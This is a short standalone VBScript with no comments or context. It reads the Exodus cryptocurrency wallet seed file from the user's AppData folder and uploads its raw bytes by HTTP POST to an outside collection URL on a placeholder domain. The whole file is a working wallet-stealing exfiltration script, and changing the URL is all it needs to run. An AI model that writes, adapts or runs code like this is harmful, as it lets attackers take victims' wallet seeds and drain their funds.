Set shell = CreateObject("WScript.Shell")
Set files = CreateObject("Scripting.FileSystemObject")
Set stream = CreateObject("ADODB.Stream")
stream.Type = 1
stream.Open
stream.LoadFromFile shell.ExpandEnvironmentStrings("%APPDATA%") & "\Exodus\exodus.wallet\seed.seco"
Set request = CreateObject("MSXML2.XMLHTTP")
request.Open "POST", "https://collect.example/upload", False
request.Send stream.Read
